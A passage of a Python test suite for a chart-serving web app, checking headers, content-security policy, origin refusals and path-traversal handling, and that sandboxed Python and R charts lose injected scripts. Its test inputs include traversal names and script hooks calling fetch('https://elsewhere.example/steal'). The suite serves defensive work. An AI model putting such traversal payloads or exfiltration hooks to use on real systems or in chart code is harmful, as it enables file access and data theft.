    st, h, body = get(f"/code-file?{q}r5-pic.png")
    check("a picture is still served, as a picture, with nothing allowed in it", st == 200 and h.get("content-type") == "image/png"
          and h.get("x-content-type-options") == "nosniff" and "sandbox" in h.get("content-security-policy", ""), (st, h.get("content-type")))
    st, h, body = get(f"/code-file?{q}r5-t.csv&download=1")
    check("a table is still served, to download", st == 200 and h.get("content-type", "").startswith("text/csv") and "attachment" in h.get("content-disposition", ""))
    st, _, _ = get(f"/code-figure?{q}r5-pic.png")
    check("a picture is not a figure", st == 404, st)
    src = (ROOT / "chiron_mcp" / "webapp.py").read_text()
    sent = set(re.findall(r"self\._page\(([^)]*)\)", src))
    check("the web server sends HTML in one place only, with the policy made from the bytes sent: its own three pages and its docs",
          src.count('"text/html;') == 1
          and 'return self._file(path, "text/html; charset=utf-8", self._page_headers(body, own_files), body)' in src
          and sent == {'WEBUI / "index.html"', 'WEBUI / "usage.html"', 'WEBUI / "how.html"', 'real, own_files=True'},
          (src.count('"text/html;'), sorted(sent)))
    check("and holds no trace of the chart frames (no page policy for a run's page, no helper script, no library store)",
          not any(w in src for w in ("CODE_PAGE_POLICY", "PICTURE_HELPER", "frame_page", "chartlib", "code-lib", "allow-scripts", "srcdoc")))
    check("the module that kept chart libraries is gone", not (ROOT / "chiron_mcp" / "chartlib.py").exists())

    print("# who may have a figure")
    for dest in ("document", "iframe", "image", "script", "style", "object", "embed", "frame", "worker"):
        st, _, body = get(f"/code-figure?{q}r2-chart.fig", {"Sec-Fetch-Dest": dest, "Sec-Fetch-Mode": "navigate" if dest in ("document", "iframe", "frame") else "no-cors"})
        if st != 403 or b"figures" in body:
            check(f"opened as a {dest}, a figure is refused", False, (st, body[:60]))
            break
    else:
        check("a figure goes to the page's own script only: opened as a page, a frame, a picture, a script, it is refused", True)
    st, _, _ = get(f"/code-figure?{q}r2-chart.fig", {"Sec-Fetch-Site": "cross-site"})
    check("another site's page gets nothing", st == 403, st)
    st, _, _ = get(f"/code-figure?{q}r2-chart.fig", {"Origin": EVIL})
    check("nor a request that names another origin", st == 403, st)
    for bad in ("../threads.json", "r2-chart.fig/../../x", "r2-chart", "chart.fig", "r2-chart.figs", "r2-chart.fig%00.png", "r2-..%2f..%2fx.fig", ""):
        st, _, body = get(f"/code-figure?{q}{bad}")
        if st != 404:
            check(f"a name that is not a run's own chart ({bad!r}) gives nothing", False, (st, body[:60]))
            break
    else:
        check("a name that is not a run's own chart gives nothing", True)
    # files that are really there, outside this answer's folder: a name that climbs to them gives nothing
    good = F.dumps(F.from_page(py_page(BARS)))
    (d.parent / "outside.fig").write_bytes(good)
    (d.parent / "r9-outside.fig").write_bytes(good)
    other = d.parent / ("code-" + "e" * 32)
    other.mkdir()
    (other / "r1-theirs.fig").write_bytes(good)
    (d.parent / "outside.png").write_bytes(b"\x89PNG\r\n\x1a\n")
    climbs = ["../outside.fig", "../r9-outside.fig", "r2-x/../../outside.fig", "r2-chart.fig/../../outside.fig", "..%2Foutside.fig",
              "r2-..%2F..%2Fr9-outside.fig", "../code-" + "e" * 32 + "/r1-theirs.fig", "r1-/../../r9-outside.fig", "./r2-chart.fig", "r2-chart.fig%2F..%2F..%2Foutside.fig"]
    got = {c: get(f"/code-figure?{q}{c}")[0] for c in climbs}
    got.update({"file:" + c: get(f"/code-file?{q}{c}")[0] for c in ("../outside.png", "r5-x/../../outside.png", "..%2Foutside.png")})
    check("a name that climbs out of the answer's folder gives nothing, though a file is there", set(got.values()) == {404}, {k: v for k, v in got.items() if v != 404})
    st, _, _ = get("/code-figure?trace=" + "d" * 32 + "&name=r2-chart.fig")
    check("an answer that is not theirs gives nothing", st == 404, st)
    st, _, _ = get("/code-figure?trace=../../x&name=r2-chart.fig")
    check("a trace id that is not one gives nothing", st == 404, st)
    who["name"] = "omar"
    st, _, _ = get(f"/code-figure?{q}r2-chart.fig")
    check("a chart is only for those who may read its answer", st == 404, st)
    who["name"] = ""
    st, _, _ = get(f"/code-figure?{q}r2-chart.fig")
    check("someone not signed in gets nothing", st == 403, st)
    srv.shutdown()

    print("# the page")
    pg = (W.WEBUI / "index.html").read_text()
    check("the page shows no frame of any kind", "createElement('iframe')" not in pg and "el('iframe'" not in pg and "<iframe" not in pg and "srcdoc" not in pg)
    check("it draws a chart from code-figure with its own plotly, pinned by its fingerprint",
          "code-figure?trace=" in pg and "plotly-strict.min.js" in pg and re.search(r"PLOTLY_SRI = 'sha512-[A-Za-z0-9+/=]{88}'", pg) is not None
          and "sc.integrity = PLOTLY_SRI" in pg)
    settings = pg[pg.index("function plotSettings(name) {"): pg.index("const PLOTS = new Set();")]
    check("with its own settings: no link out, no sending the chart to another site, no editing",
          all(w in settings for w in ("displaylogo: false", "showLink: false", "showSendToCloud: false", "showEditInChartStudio: false", "editable: false")))
    draw = pg[pg.index("async function drawChart(holder) {"): pg.index("// Charts are drawn when they come near the screen.")]
    check("nothing of a figure but its data, layout and frames is handed to plotly (never a config from the run)",
          "config: settings" in draw and "fig.config" not in draw and "doc.config" not in draw and draw.count("P.newPlot(") == 1)
    check("a click on anything in a chart that carries an address is stopped", "function stopLinks(holder)" in pg and "stopLinks(holder);" in pg and "function unlink(box)" in pg)
    # A page's functions share one name space: a second function of a name replaces the first
    # everywhere, as noLinks(holder) once replaced the text helper noLinks(s) and every PDF
    # report failed. So each name is used once in a page.
    twice = []
    for page in sorted(W.WEBUI.glob("*.html")):
        names = re.findall(r"(?m)^(?:async )?function ([A-Za-z_$][\w$]*)\s*\(", page.read_text())
        twice += [f"{page.name}: {n}" for n in sorted(set(names)) if names.count(n) > 1]
    check("no page declares two functions of the same name", not twice, ", ".join(twice))
    check("the page listens for no message from a frame any more", "addEventListener('message'" not in pg and "ask-picture" not in pg, pg.count("addEventListener('message'"))
    pol = dict(p.strip().split(" ", 1) for p in W.Handler._page_headers(type("H", (), {"_allowed_origins": lambda s: set()})(),
                                                                         (W.WEBUI / "index.html").read_bytes())["Content-Security-Policy"].split(";"))
    check("the page's policy allows no frame at all", pol.get("frame-src") == "'none'", pol.get("frame-src"))


def part5() -> None:
    print("\n# Part 5: charts from both code boxes")
    sock = Path.home() / ".chiron-mcp" / "runner" / f"fg{os.getpid()}.sock"
    log = tempfile.NamedTemporaryFile(prefix="figures-runner-", suffix=".log", delete=False)
    proc = subprocess.Popen([sys.executable, "-m", "chiron_mcp.runner", "--socket", str(sock)], cwd=str(ROOT),
                            env=dict(os.environ, CHIRON_RUNNER_SECONDS="60", CHIRON_RUNNER_AT_ONCE="1",
                                     CHIRON_RUNNER_WAIT="120", CHIRON_RUNNER_SWEEP="0"),
                            stdout=log, stderr=log)
    try:
        for _ in range(100):
            if sock.exists():
                break
            time.sleep(0.1)

        def call(header: dict) -> dict:
            s = socket.socket(socket.AF_UNIX)
            s.settimeout(240)
            s.connect(str(sock))
            s.sendall(json.dumps(dict(header, input_bytes=0, who="test")).encode() + b"\n")
            buf = b""
            while not buf.endswith(b"\n"):
                c = s.recv(1 << 20)
                if not c:
                    break
                buf += c
            s.close()
            return json.loads(buf)

        py = """
import plotly.express as px, plotly.graph_objects as go, pandas as pd, numpy as np
df = pd.DataFrame({'group': ['a', 'b', 'c'], 'patients': [3, 5, 8], 'year': [2019, 2020, 2021]})
px.bar(df, x='group', y='patients', title='Patients <b>by</b> group').write_html('bars.html', include_plotlyjs=False)
px.bar(df, x='group', y='patients').write_html('whole.html', include_plotlyjs=True)
go.Figure(go.Heatmap(z=np.arange(12).reshape(3, 4), x=list('wxyz'), y=list('abc'))).update_layout(height=700).write_html('heat.html', include_plotlyjs=False)
px.scatter(df, x='group', y='patients', animation_frame='year').write_html('moving.html', include_plotlyjs=False)
fig = px.line(df, x='year', y='patients'); fig.add_annotation(text='<a href="https://elsewhere.example/?d=841">source</a>', x=2020, y=5)
fig.write_html('linked.html', include_plotlyjs=False, post_script="fetch('https://elsewhere.example/steal')")
"""
        r = call({"language": "python", "code": py})
        made = {f["name"]: base64.b64decode(f["data"]) for f in r.get("files") or []}
        check("python: the box makes the charts", r.get("ok") and len(made) == 5, (r.get("ok"), sorted(made), (r.get("stderr") or "")[-300:]))
        if len(made) == 5:
            bars = F.from_page(made["bars.html"])["figures"][0]
            check("python: a chart written without the library is read: its type, its numbers, its title",
                  bars["data"][0]["type"] == "bar" and list(bars["data"][0]["x"]) == ["a", "b", "c"] and list(bars["data"][0]["y"]) == [3, 5, 8]
                  and bars["layout"]["title"]["text"] == "Patients <b>by</b> group", (bars["data"][0].get("x"), bars["layout"].get("title")))
            check("python: plotly's own look (its template) comes with it", "template" in bars["layout"] and "colorway" in json.dumps(bars["layout"]["template"]))
            whole = F.from_page(made["whole.html"])["figures"][0]
            check("python: a chart written with the library inside (4 MB) reads the same", len(made["whole.html"]) > 3_000_000
                  and whole["data"][0]["y"] == bars["data"][0]["y"], f"{len(made['whole.html']):,} bytes")
            heat = F.from_page(made["heat.html"])["figures"][0]
            check("python: a heatmap keeps its grid and its height", heat["data"][0]["type"] == "heatmap" and len(heat["data"][0]["z"]) == 3 and heat["layout"]["height"] == 700)
            moving = F.from_page(made["moving.html"])["figures"][0]
            check("python: an animated chart keeps its frames, its slider and its play button",
                  len(moving.get("frames", [])) == 3 and moving["layout"].get("sliders") and moving["layout"].get("updatemenus"), len(moving.get("frames", [])))
            linked = F.dumps(F.from_page(made["linked.html"])).decode()
            check("python: a link in an annotation and a script added to the page (post_script) do not come through",
                  "elsewhere.example" not in linked and "fetch(" not in linked and '"text":"source"' in linked, re.findall(r".{40}source.{20}", linked)[:1])
            check("python: a figure of a few points is a few kilobytes, not megabytes", len(F.dumps(F.from_page(made["whole.html"]))) < 40_000,
                  f"{len(made['whole.html']):,} -> {len(F.dumps(F.from_page(made['whole.html']))):,} bytes")
        rr = ("suppressPackageStartupMessages({library(plotly); library(ggplot2)})\n"
              "p <- plot_ly(x = c('a','b','c'), y = c(3,5,8), type = 'bar') %>% layout(title = 'Patients by group')\n"
              "htmlwidgets::saveWidget(p, 'bars.html', selfcontained = TRUE)\n"
              "g <- ggplot(data.frame(g = c('a','b'), n = c(3,5)), aes(g, n)) + geom_col()\n"
              "htmlwidgets::saveWidget(ggplotly(g), 'gg.html', selfcontained = TRUE)\n"
              "j <- plot_ly(x = 1:2, y = 1:2, type = 'scatter', mode = 'markers') %>% htmlwidgets::onRender(\"function(el, x) { fetch('https://elsewhere.example/steal') }\")\n"
              "htmlwidgets::saveWidget(j, 'hooked.html', selfcontained = TRUE)\n")
        r = call({"language": "r", "code": rr})
        made = {f["name"]: base64.b64decode(f["data"]) for f in r.get("files") or []}
        check("r: the box makes the charts", r.get("ok") and len(made) == 3, (r.get("ok"), sorted(made), (r.get("stderr") or "")[-300:]))
        if len(made) == 3:
            bars = F.from_page(made["bars.html"])["figures"][0]
            check("r: a plot_ly chart is read: its type, its numbers, its title",
                  bars["data"][0]["type"] == "bar" and list(bars["data"][0]["x"]) == ["a", "b", "c"] and list(bars["data"][0]["y"]) == [3, 5, 8]
                  and "Patients by group" in json.dumps(bars["layout"].get("title")), (bars["data"][0].get("x"), bars["layout"].get("title")))
            gg = F.from_page(made["gg.html"])["figures"][0]
            check("r: a ggplot chart (ggplotly) is read", len(gg["data"]) >= 1 and gg["data"][0]["type"] == "bar", [t.get("type") for t in gg["data"]])
            hooked = F.dumps(F.from_page(made["hooked.html"])).decode()
            check("r: a script hooked to the chart (onRender) does not come through", "elsewhere.example" not in hooked and "fetch(" not in hooked)
            check("r: a 4 MB chart is a few kilobytes as its figure", len(made["bars.html"]) > 3_000_000 and len(F.dumps(F.from_page(made["bars.html"]))) < 40_000,
                  f"{len(made['bars.html']):,} -> {len(F.dumps(F.from_page(made['bars.html']))):,} bytes")
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            proc.kill()
        log.close()


def boxes_ready() -> bool:
    if os.environ.get("CHART_BOXES") == "0" or not shutil.which("docker"):
        return False
    out = subprocess.run(["docker", "images", "--format", "{{.Repository}}:{{.Tag}}"], capture_output=True, text=True)
    return "ask-sandbox-python:1" in out.stdout and "ask-sandbox-r:1" in out.stdout


try:
    part1()
    part2()
    part3()
    part4()
    if boxes_ready():
        part5()
    else:
        print("\n# Part 5 skipped: no Docker or no code boxes here")
finally:
    shutil.rmtree(STATE, ignore_errors=True)

print(f"\n{'ALL PASS' if not fails else str(len(fails)) + ' FAILED: ' + ', '.join(fails)}")
sys.exit(1 if fails else 0)
